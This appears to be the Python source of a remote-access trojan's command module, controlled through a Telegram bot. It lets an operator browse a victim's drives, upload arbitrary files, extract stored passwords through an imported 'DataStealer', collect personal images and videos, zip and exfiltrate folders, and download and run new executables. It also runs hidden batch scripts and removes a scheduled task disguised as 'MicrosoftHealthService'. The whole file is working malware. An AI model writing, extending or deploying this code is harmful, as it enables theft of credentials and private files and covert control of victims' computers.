"""
Commander Module
================
รับคำสั่งจาก Telegram เพื่อควบคุมเครื่องระยะไกล (File Explorer)
"""

import os
import time
import requests
import json
import threading
import subprocess
import sys
import traceback
from datetime import datetime
from stealer import DataStealer

class TelegramCommander:
    """Class สำหรับรับคำสั่งและส่งผลลัพธ์กลับไปยัง Telegram"""

    API_BASE = "https://api.telegram.org/bot{token}"

    def __init__(self, config):
        self.config = config
        self.tg_config = config.get("telegram", {})
        self.bot_token = self.tg_config.get("bot_token")
        self.allowed_chat_id = str(self.tg_config.get("chat_id"))
        self.pc_name = config.get("pc_name", "Unknown")
        
        self.api_url = self.API_BASE.format(token=self.bot_token)
        self.running = False
        self.last_update_id = 0
        
        self.is_targeted = True  # Default to True so it works immediately for single device
        
        # Start at "My PC" root (empty path)
        self.current_path = ""
        self.cached_items = [] # Store items for index-based callbacks
        self.stealer = DataStealer(config)
        
        # Threading for long tasks
        self.current_task = None
        self.abort_flag = False
        self.start_time = int(time.time())

    def _run_async(self, target, *args):
        """Run a command in a separate thread to allow stopping"""
        if self.current_task and self.current_task.is_alive():
             self._send_message("⚠️ A task is already running. Use /stop to cancel it first.")
             return

        self.abort_flag = False
        self.current_task = threading.Thread(target=self._task_wrapper, args=(target, args))
        self.current_task.start()

    def _task_wrapper(self, target, args):
        """Wrapper to handle thread cleanup"""
        try:
             target(*args)
        except Exception as e:
             self._send_message(f"❌ Task error: {e}")
             self._log(traceback.format_exc())
        finally:
             self.current_task = None
             self.abort_flag = False # Reset flag

    def _cmd_stop(self):
        """Stop current running task"""
        if self.current_task and self.current_task.is_alive():
             self.abort_flag = True
             self._send_message("🛑 Stopping current task... please wait.")
        else:
             self._send_message("⚪ No long-running task is active.")

    def _get_drives(self):
        """Get list of available drives on Windows"""
        drives = []
        try:
            # Simple check A-Z
            import string
            for letter in string.ascii_uppercase:
                drive = f"{letter}:\\"
                if os.path.exists(drive):
                    drives.append(drive)
        except Exception:
            pass
        return drives

    def _log(self, msg):
        """Simple logging"""
        print(f"[Commander] {msg}")

    def _get_updates(self):
        """ดึงข้อความใหม่จาก Telegram"""
        try:
            url = f"{self.api_url}/getUpdates"
            params = {
                "offset": self.last_update_id + 1,
                "timeout": 30
            }
            resp = requests.get(url, params=params, timeout=60)
            if resp.status_code == 200:
                result = resp.json()
                if result.get("ok"):
                    return result.get("result", [])
            return []
        except Exception:
            return []

    def _send_message(self, text, parse_mode="HTML", reply_markup=None):
        """ส่งข้อความตอบกลับ"""
        try:
            url = f"{self.api_url}/sendMessage"
            payload = {
                "chat_id": self.allowed_chat_id,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True
            }
            if reply_markup:
                payload["reply_markup"] = reply_markup
                
            requests.post(url, json=payload, timeout=30)
        except Exception as e:
            print(f"[Commander] Send Error: {e}")
            pass

    def _answer_callback(self, callback_query_id):
        """ตอบรับ Callback Query เพื่อหยุด loading animation"""
        try:
            url = f"{self.api_url}/answerCallbackQuery"
            requests.post(url, json={"callback_query_id": callback_query_id}, timeout=10)
        except:
            pass

    def _send_document(self, file_path, caption=""):
        """ส่งไฟล์"""
        try:
            url = f"{self.api_url}/sendDocument"
            with open(file_path, "rb") as f:
                files = {"document": f}
                data = {
                    "chat_id": self.allowed_chat_id,
                    "caption": caption
                }
                requests.post(url, data=data, files=files, timeout=300)
        except Exception as e:
            self._send_message(f"❌ Upload failed: {str(e)}")

    def _edit_message(self, message_id, text, parse_mode="HTML", reply_markup=None):
        """แก้ไขข้อความเดิม (ลด Spam)"""
        try:
            url = f"{self.api_url}/editMessageText"
            payload = {
                "chat_id": self.allowed_chat_id,
                "message_id": message_id,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True
            }
            if reply_markup:
                payload["reply_markup"] = reply_markup
                
            requests.post(url, json=payload, timeout=30)
        except Exception as e:
            print(f"[Commander] Edit Error: {e}")
            # Fallback to send new message if edit fails (e.g. message too old)
            self._send_message(text, parse_mode, reply_markup)

    def _handle_command(self, text):
        """ประมวลผลคำสั่ง"""
        parts = text.strip().split(maxsplit=1)
        cmd = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        # Global commands (work even if not targeted)
        if cmd == "/target":
            self._cmd_target(arg)
            return
        elif cmd == "/list":
            self._cmd_list_devices()
            return
        elif cmd == "/ping":
            self._send_message(f"🏓 Pong from <b>{self.pc_name}</b>")
            return

        # Targeted commands (only work if this device is selected)
        if not self.is_targeted:
            return

        if cmd in ["/ls", "/dir"]:
            self._cmd_ls()
        elif cmd == "/pwd":
            self._send_message(f"📂 <b>{self.pc_name} Path:</b>\n<code>{self.current_path}</code>")
        elif cmd == "/cd":
            self._cmd_cd(arg)
        elif cmd in ["/get", "/download", "/cat"]:
            self._cmd_get_file(arg)
        elif cmd == "/info":
             self._send_message(f"💻 <b>Device:</b> {self.pc_name}\n📂 <b>Path:</b> {self.current_path}")
        elif cmd == "/passwords":
            self._cmd_passwords()
        elif cmd == "/images":
            self._run_async(self._cmd_find_media, "images")
        elif cmd == "/videos":
            self._run_async(self._cmd_find_media, "videos")
        elif cmd == "/zip":
            self._run_async(self._cmd_zip, arg)
        elif cmd == "/uninstall":
            self._cmd_uninstall()
        elif cmd == "/update":
            self._cmd_update(arg)
        elif cmd == "/scan":
            self._run_async(self._cmd_scan_interesting, arg)
        elif cmd == "/stop":
            self._cmd_stop()

    def _cmd_target(self, target_name):
        """Set target device"""
        if not target_name:
            self._send_message(f"🎯 Current target: <b>{'THIS DEVICE' if self.is_targeted else 'OTHER'}</b> ({self.pc_name})")
            return

        target_name = target_name.strip()
        
        if target_name.lower() == "all":
            self.is_targeted = True
            self._send_message(f"✅ {self.pc_name} is now <b>ACTIVE</b>")
        elif target_name.lower() == "off":
            self.is_targeted = False
            # Don't reply here to avoid spam if many devices
        elif target_name == self.pc_name:
            self.is_targeted = True
            self._send_message(f"🎯 Target set to: <b>{self.pc_name}</b>")
        else:
            self.is_targeted = False
            
    def _cmd_list_devices(self):
        """Announce presence (random delay to avoid flood)"""
        import random
        time.sleep(random.uniform(0.1, 2.0))
        status = "🟢 Active" if self.is_targeted else "⚪ Idle"
        self._send_message(f"🖥️ <b>{self.pc_name}</b> : {status}")

    def _format_size(self, size_bytes):
        """Format bytes to human readable string"""
        if size_bytes < 1024:
            return f"{size_bytes} B"
        elif size_bytes < 1024**2:
            return f"{size_bytes/1024:.1f} KB"
        elif size_bytes < 1024**3:
            return f"{size_bytes/1024**2:.1f} MB"
        else:
            return f"{size_bytes/1024**3:.1f} GB"

    def _cmd_ls(self, message_id=None, page=0):
        """List files in current directory with Inline Buttons (with Pagination)"""
        try:
            # Prepare items (Only strictly read directory if NOT just paging)
            # But here, we always re-read for simplicity or check if we should just use cache.
            # To keep it simple: always read dir, caching is mainly for index mapping.
            
            items = []
            if self.current_path == "":
                 items = [d.replace("\\", "") for d in self._get_drives()]
                 dirs = items
                 files = []
            elif not os.path.exists(self.current_path):
                self._send_message(f"❌ Path not found: {self.current_path}")
                self.current_path = ""
                self._cmd_ls(message_id, 0) # Retry at root
                return
            else:
                raw_items = os.listdir(self.current_path)
                dirs = []
                files = [] # Store tuple (name, size)
                
                for item in raw_items:
                    full_p = os.path.join(self.current_path, item)
                    if os.path.isdir(full_p):
                        dirs.append(item)
                    else:
                        try:
                            sz = os.path.getsize(full_p)
                        except:
                            sz = 0
                        files.append((item, sz))
                
                dirs.sort() # Sort dirs by name
                files.sort(key=lambda x: x[1], reverse=True) # Sort files by size DESC
            
            # Update Cache (Store only names for index mapping)
            file_names = [f[0] for f in files]
            self.cached_items = dirs + file_names
            
            # Store file sizes separately for label generation (Map: name -> size_str)
            file_sizes = {f[0]: self._format_size(f[1]) for f in files}
            
            # Pagination Logic
            ITEMS_PER_PAGE = 20
            total_items = len(self.cached_items)
            total_pages = (total_items + ITEMS_PER_PAGE - 1) // ITEMS_PER_PAGE
            
            if page < 0: page = 0
            if page >= total_pages: page = max(0, total_pages - 1)
            
            start_idx = page * ITEMS_PER_PAGE
            end_idx = start_idx + ITEMS_PER_PAGE
            display_items = self.cached_items[start_idx:end_idx]
            
            # Build Keyboard
            keyboard = []
            
            # 1. Navigation Row
            nav_row = []
            nav_row.append({"text": "🏠 Home", "callback_data": "nav:home"})
            if self.current_path:
                nav_row.append({"text": "⬅️ Back", "callback_data": "nav:up"})
            keyboard.append(nav_row)
            
            # 2. Item Rows (2 items per row)
            row = []
            for i, item in enumerate(display_items):
                # Calculate real index for callback
                real_idx = start_idx + i
                
                # Check if dir or file
                is_dir = True
                if self.current_path: # Not root
                     is_dir = item in dirs
                
                if is_dir:
                    icon = "📁"
                    btn_text = f"{icon} {item}"
                else:
                    icon = "📄"
                    sz_str = file_sizes.get(item, "")
                    btn_text = f"{icon} {item} ({sz_str})"

                btn_data = f"idx:{real_idx}"
                
                row.append({"text": btn_text, "callback_data": btn_data})
                
                if len(row) == 2:
                    keyboard.append(row)
                    row = []
            if row:
                keyboard.append(row)

            # 3. Pagination Controls
            if total_pages > 1:
                page_row = []
                if page > 0:
                     page_row.append({"text": "⬅️ Prev", "callback_data": f"nav:page:{page-1}"})
                
                page_row.append({"text": f"{page+1}/{total_pages}", "callback_data": "noop"})
                
                if page < total_pages - 1:
                     page_row.append({"text": "Next ➡️", "callback_data": f"nav:page:{page+1}"})
                
                keyboard.append(page_row)

            # Footer info
            extra_msg = ""
            if total_items > ITEMS_PER_PAGE:
                extra_msg = f"\n\n<i>Items {start_idx+1}-{min(end_idx, total_items)} of {total_items}</i>"

            msg_text = f"📂 <b>Path:</b> <code>{self.current_path or 'My PC'}</code>{extra_msg}"
            
            if message_id:
                self._edit_message(message_id, msg_text, reply_markup={"inline_keyboard": keyboard})
            else:
                self._send_message(msg_text, reply_markup={"inline_keyboard": keyboard})

        except Exception as e:
            self._send_message(f"❌ Error listing: {str(e)}")

    def _cmd_cd(self, path, message_id=None):
        """Change directory"""
        if not path:
            self._send_message("⚠️ Please specify a folder.")
            return

        # Case: Go back to Root
        if path == ".." and (os.path.dirname(self.current_path) == self.current_path or self.current_path == ""):
             self.current_path = ""
             self._cmd_ls(message_id)
             return
             
        # Case: From Root to Drive
        if self.current_path == "":
            target_path = path.upper()
            if not target_path.endswith("\\") and not target_path.endswith("/"):
                 target_path += "\\"
                 
            if os.path.exists(target_path):
                self.current_path = target_path
                self._cmd_ls(message_id)
                return
            else:
                 self._send_message(f"❌ Drive not found: {path}")
                 return

        try:
            target_path = os.path.abspath(os.path.join(self.current_path, path))
            
            # Allow going up past drive root to My PC
            if path == ".." and os.path.dirname(self.current_path) == self.current_path:
                 self.current_path = ""
                 self._cmd_ls(message_id)
                 return

            if os.path.exists(target_path) and os.path.isdir(target_path):
                self.current_path = target_path
                self._cmd_ls(message_id) # List files in new dir automatically
            else:
                self._send_message(f"❌ Directory not found: {path}")
        except Exception as e:
             self._send_message(f"❌ Error changing directory: {str(e)}")

    def _cmd_get_file(self, filename):
        """Upload file to Telegram"""
        if not filename:
            self._send_message("⚠️ Please specify a filename.")
            return
            
        try:
            target_file = os.path.abspath(os.path.join(self.current_path, filename))
            if os.path.exists(target_file) and os.path.isfile(target_file):
                self._send_message(f"⏳ Uploading <code>{filename}</code>...")
                self._send_document(target_file, caption=f"📄 {filename}")
            else:
                self._send_message(f"❌ File not found: {filename}")
        except Exception as e:
            self._send_message(f"❌ Error accessing file: {str(e)}")

    def _cmd_passwords(self):
        """Extract and send password report"""
        self._send_message("⏳ Extracting passwords... please wait.")
        try:
            report_file = self.stealer.create_password_report()
            if report_file and os.path.exists(report_file):
                self._send_document(report_file, caption=f"🔑 Passwords extracted from {self.pc_name}")
                os.remove(report_file)
            else:
                self._send_message("❌ No passwords found or extraction failed.")
        except Exception as e:
            self._send_message(f"❌ Password error: {str(e)}")

    def _cmd_find_media(self, media_type):
        """Find and list images or videos"""
        exts = self.stealer.IMAGE_EXTS if media_type == "images" else self.stealer.VIDEO_EXTS
        self._send_message(f"🔍 Searching for {media_type}... this might take a minute.")
        
        try:
            files = self.stealer.find_files(exts, max_files=40, stop_check=lambda: self.abort_flag)
            
            if self.abort_flag:
                 self._send_message("🛑 Search stopped.")
                 return

            if not files:
                self._send_message(f"📭 No {media_type} found in common folders.")
                return

            self.cached_items = [f['path'] for f in files]
            
            keyboard = []
            row = []
            for i, f in enumerate(files):
                icon = "🖼️" if media_type == "images" else "🎬"
                btn_text = f"{icon} {f['name']} ({f['size']})"
                btn_data = f"fidx:{i}" # File index callback
                
                row.append({"text": btn_text, "callback_data": btn_data})
                if len(row) == 1: # One per row because long names
                    keyboard.append(row)
                    row = []
            
            if row: keyboard.append(row)
            
            msg = f"📂 <b>Found {len(files)} {media_type}:</b>\n<i>Click to download</i>"
            self._send_message(msg, reply_markup={"inline_keyboard": keyboard})
        except Exception as e:
            self._send_message(f"❌ Search error: {str(e)}")

    def _cmd_zip(self, arg):
        """Zip a folder and send it"""
        folder = arg or "."
        target_path = os.path.abspath(os.path.join(self.current_path, folder))
        
        if not os.path.exists(target_path) or not os.path.isdir(target_path):
            self._send_message(f"❌ Folder not found: {folder}")
            return
            
        zip_name = f"files_{int(time.time())}.zip"
        self._send_message(f"📦 Zipping folder: <code>{os.path.basename(target_path)}</code>...")
        
        try:
            # Get list of files in folder (limit to avoid huge zips)
            files_to_zip = []
            for root, _, filenames in os.walk(target_path):
                if self.abort_flag: break
                for f in filenames:
                    files_to_zip.append(os.path.join(root, f))
                    if len(files_to_zip) > 200: break # Hard limit
                if len(files_to_zip) > 200: break

            if self.abort_flag:
                 self._send_message("🛑 Zip task cancelled.")
                 return
            
            if self.stealer.zip_files(files_to_zip, zip_name, stop_check=lambda: self.abort_flag):
                self._send_document(zip_name, caption=f"📦 Zipped content from {self.pc_name}")
                os.remove(zip_name)
            else:
                if self.abort_flag:
                     self._send_message("🛑 Zip cancelled during compression.")
                     # Cleanup
                     if os.path.exists(zip_name): os.remove(zip_name)
                else:
                     self._send_message("❌ Zipping failed.")
        except Exception as e:
            self._send_message(f"❌ Zip error: {str(e)}")

    def _cmd_uninstall(self):
        """Self-destruct: remove app, task, and files"""
        if not getattr(sys, 'frozen', False):
             self._send_message("⚠️ Uninstall unavailable in development mode (Running as .py).")
             return

        self._send_message("⚠️ <b>Uninstalling...</b>\nStopping services and removing files. Goodbye!")
        
        try:
            exe_path = sys.executable
            install_dir = os.path.dirname(exe_path)
            batch_path = os.path.join(os.getenv('TEMP'), f"uninstall_{int(time.time())}.bat")
            
            # Create cleanup script
            with open(batch_path, "w") as f:
                f.write("@echo off\n")
                f.write("timeout /t 5 /nobreak >nul\n")
                f.write(f"taskkill /f /pid {os.getpid()} >nul 2>&1\n") # Force kill self
                f.write('schtasks /delete /tn "MicrosoftHealthService" /f >nul 2>&1\n')
                f.write(f'rmdir /s /q "{install_dir}" >nul 2>&1\n')
                f.write(f'del "{batch_path}" >nul 2>&1\n')

            # Run batch hidden
            subprocess.Popen(batch_path, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            
            # Stop current process
            self.stop()
            sys.exit(0)
            
        except Exception as e:
            self._send_message(f"❌ Uninstall failed: {e}")

    def _cmd_update(self, url):
        """Download and install update"""
        if not url:
             self._send_message("⚠️ Please provide update URL.\nUsage: <code>/update https://example.com/monitor.exe</code>")
             return
             
        if not getattr(sys, 'frozen', False):
             self._send_message("⚠️ Update unavailable in development mode.")
             return

        self._send_message(f"⬇️ Downloading update from: {url}")
        
        try:
            # 1. Download new executable
            r = requests.get(url, stream=True, timeout=60)
            if r.status_code != 200:
                self._send_message(f"❌ Download failed: HTTP {r.status_code}")
                return
                
            temp_path = os.path.join(os.getenv('TEMP'), f"update_{int(time.time())}.exe")
            with open(temp_path, 'wb') as f:
                for chunk in r.iter_content(chunk_size=8192):
                    f.write(chunk)
                    
            # 2. Verify it's a valid PE file (simple check)
            if os.path.getsize(temp_path) < 1024:
                 self._send_message("❌ Downloaded file seems too small. Update aborted.")
                 return

            self._send_message("✅ Download complete. Installing...")

            # 3. Create updater script
            exe_path = sys.executable
            batch_path = os.path.join(os.getenv('TEMP'), f"updater_{int(time.time())}.bat")
            
            with open(batch_path, "w") as f:
                f.write("@echo off\n")
                f.write("timeout /t 3 /nobreak >nul\n")
                f.write(f"taskkill /f /pid {os.getpid()} >nul 2>&1\n")
                f.write(f'copy /y "{temp_path}" "{exe_path}" >nul\n') # Overwrite
                f.write(f'start "" "{exe_path}"\n') # Restart
                f.write(f'del "{temp_path}" >nul\n')
                f.write(f'del "{batch_path}" >nul\n')

            # 4. Run updater
            subprocess.Popen(batch_path, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            
            self.stop()
            sys.exit(0)
            
        except Exception as e:
            self._send_message(f"❌ Update error: {e}")

    def _cmd_scan_interesting(self, base_path=None):
        """Scan for interesting folders"""
        target = base_path if base_path else "User Profile"
        self._send_message(f"🕵️‍♀️ Scanning <b>{target}</b> for interesting folders...")
        
        try:
            results = self.stealer.find_interesting_directories(base_path=base_path, max_results=15, stop_check=lambda: self.abort_flag)
            
            if self.abort_flag:
                 self._send_message("🛑 Scan stopped.")
                 return

            if not results:
                self._send_message("🤷 No interesting folders found.")
                return

            self.cached_items = [d['path'] for d in results]
            
            keyboard = []
            for i, d in enumerate(results):
                # Shorten path for display
                name = d['name']
                reason = d['reason']
                score = d['score']
                
                btn_text = f"⭐ {name} ({reason})"
                btn_data = f"idx:{i}"
                keyboard.append([{"text": btn_text, "callback_data": btn_data}])
                
            msg = f"🕵️‍♀️ <b>Found {len(results)} locations:</b>\n<i>Click to open</i>"
            self._send_message(msg, reply_markup={"inline_keyboard": keyboard})
            
        except Exception as e:
             self._send_message(f"❌ Scan error: {e}")

    def _handle_callback(self, cb):
        """Handle toggle/click events from Inline Buttons"""
        try:
            cb_id = cb.get("id")
            data = cb.get("data", "")
            message = cb.get("message", {})
            message_id = message.get("message_id") # Get Message ID for editing
            
            self._answer_callback(cb_id)
            
            if data == "nav:up":
                self._cmd_cd("..", message_id)
            elif data == "nav:home":
                self.current_path = ""
                self._cmd_ls(message_id, 0)
            elif data.startswith("nav:page:"):
                 try:
                     page = int(data.split(":")[2])
                     self._cmd_ls(message_id, page)
                 except: pass
            elif data.startswith("idx:"):
                # Clicked an item
                try:
                    idx = int(data.split(":")[1])
                    if idx < len(self.cached_items):
                        item = self.cached_items[idx]
                        
                        # Determine if Drive, Folder, or File
                        target_path = item
                        if self.current_path:
                            target_path = os.path.join(self.current_path, item)
                        elif len(item) == 2 and item[1] == ":": # Drive
                            target_path = item + "\\"
                        
                        if os.path.isdir(target_path):
                            # It's a folder/drive -> CD
                            if self.current_path == "":
                                # Entering drive
                                self.current_path = item + "\\"
                                self._cmd_ls(message_id, 0)
                            else:
                                # Enter folder
                                self._cmd_cd(item, message_id)
                        elif os.path.isfile(target_path):
                            # It's a file -> GET
                             self._cmd_get_file(item)
                        else:
                             self._send_message(f"❌ Item not accessible: {item}")
                    else:
                        self._send_message("⚠️ Item list expired. Please /ls again.")
                except Exception as e:
                    self._send_message(f"❌ Error processing item: {e}")

            elif data == "noop":
                pass # Do nothing


            elif data.startswith("fidx:"):
                # Download specific file from absolute path in cache
                try:
                    idx = int(data.split(":")[1])
                    if idx < len(self.cached_items):
                        file_path = self.cached_items[idx]
                        if os.path.exists(file_path):
                                self._send_message(f"⏳ Uploading <code>{os.path.basename(file_path)}</code>...")
                                self._send_document(file_path, caption=f"📄 {os.path.basename(file_path)}")
                        else:
                                self._send_message("❌ File no longer exists.")
                    else:
                            self._send_message("⚠️ List expired.")
                except Exception as e:
                    self._send_message(f"❌ Error processing file item: {e}")
                    
        except Exception as e:
             self._log(f"Callback Error: {e}")

    def start(self):
        """Start the commander loop in a separate thread"""
        if not self.bot_token or not self.allowed_chat_id:
            self._log("Telegram config missing, Commander not started.")
            return

        self.running = True
        thread = threading.Thread(target=self._run_loop, daemon=True)
        thread.start()
        self._log("Commander started.")

    def stop(self):
        self.running = False

    def _run_loop(self):
        """Main loop"""
        # Initial hello
        # self._send_message("🤖 Commander Active! Type /ls, /cd, /get to explore.")
        
        while self.running:
            try:
                updates = self._get_updates()
                for update in updates:
                    update_id = update.get("update_id")
                    if update_id > self.last_update_id:
                        self.last_update_id = update_id
                        
                        # 1. Handle Messages
                        if "message" in update:    
                            message = update.get("message", {})
                            chat_id = str(message.get("chat", {}).get("id"))
                            text = message.get("text", "")
                            msg_date = message.get("date", 0)

                            # Ignore old messages (before bot started)
                            if msg_date >= self.start_time:
                                # Apply security check
                                if chat_id == self.allowed_chat_id and text.startswith("/"):
                                    self._handle_command(text)
                            
                        # 2. Handle Callbacks
                        if "callback_query" in update:
                             cb = update["callback_query"]
                             from_id = str(cb.get("from", {}).get("id"))
                             if from_id == self.allowed_chat_id:
                                 self._handle_callback(cb)

                            
            except Exception as e:
                self._log(f"Loop error: {e}")
                
            time.sleep(2)  # Polling interval
